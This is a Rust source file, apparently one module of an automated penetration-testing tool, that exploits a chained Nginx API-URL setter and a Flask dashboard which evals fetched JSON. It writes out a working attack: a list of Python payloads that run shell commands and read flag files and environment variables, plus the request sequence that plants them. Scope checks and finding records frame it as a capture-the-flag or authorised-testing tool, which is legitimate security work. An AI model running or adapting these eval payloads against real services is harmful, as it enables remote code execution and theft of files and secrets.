//! Nginx `js_content` API-URL pivot.
//!
//! The gateway stores an arbitrary API URL and its `/name` endpoint returns a
//! stored string verbatim. Pointing the API URL at `/name`, with the stored
//! name set to a JSON document whose `script` key is Python, makes the Flask
//! dashboard `eval` attacker-controlled code.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum NginxEvalError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct NginxEvalInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct NginxEvalSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const SCRIPTS: &[&str] = &[
    "__import__('os').popen('cat /FLAG.txt').read()",
    "__import__('os').popen('cat /flag.txt').read()",
    "__import__('os').popen('cat /flag').read()",
    "open('/FLAG.txt').read()",
    "__import__('subprocess').check_output(['cat','/FLAG.txt']).decode()",
    "__import__('os').popen('printenv FLAG').read()",
];

pub async fn run(input: NginxEvalInput) -> Result<NginxEvalSummary, NginxEvalError> {
    let target = Url::parse(&input.target)
        .map_err(|error| NginxEvalError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    origin.set_fragment(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(10))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| NginxEvalError::Setup(error.to_string()))?;
    let mut summary = NginxEvalSummary::default();

    for script in SCRIPTS {
        if summary.attempted >= input.max_requests {
            break;
        }
        let payload = serde_json::to_string(&json!({"script": script}))?;
        for (path, param, value) in [
            ("/name/set", "name", payload.as_str()),
            ("/api/set", "url", "http://nginx/name/get"),
        ] {
            if summary.attempted >= input.max_requests {
                break;
            }
            let Ok(mut url) = Url::parse(&format!("{origin}{path}")) else {
                continue;
            };
            url.query_pairs_mut().append_pair(param, value);
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            summary.attempted += 1;
            let _ = client.get(url).send().await;
        }
        for path in ["/app", "/", "/api/get"] {
            if summary.attempted >= input.max_requests {
                break;
            }
            let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                continue;
            };
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            summary.attempted += 1;
            let Ok(response) = client.get(url.clone()).send().await else {
                continue;
            };
            let text = response.text().await.unwrap_or_default();
            let Some(flag) = dh_core::flag::find_flag(&text) else {
                continue;
            };
            let finding = create_finding(&input, &url, script, &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }
    }
    summary
        .notes
        .push("nginx API-URL pivot did not reach a flag".to_string());
    Ok(summary)
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, NginxEvalError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &NginxEvalInput,
    url: &Url,
    script: &str,
    flag: &str,
) -> Result<FindingId, NginxEvalError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| NginxEvalError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("stacked API configuration leads to eval on {}", url.path()),
        class: VulnClass::CommandInjection,
        cwe: Some("CWE-95".to_string()),
        endpoint_id: None,
        param: Some("url".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(format!(
            "Writing the API URL and the stored name made the dashboard eval `{script}` and return the flag."
        )),
        remediation: Some(
            "Never eval data fetched over the network, and do not expose setters for internal service URLs."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "nginx-eval".to_string(),
        validated_by: Some("nginx-eval".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url.as_str(), "script": script, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("nginx-eval-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "nginx-eval"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "nginx-eval",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
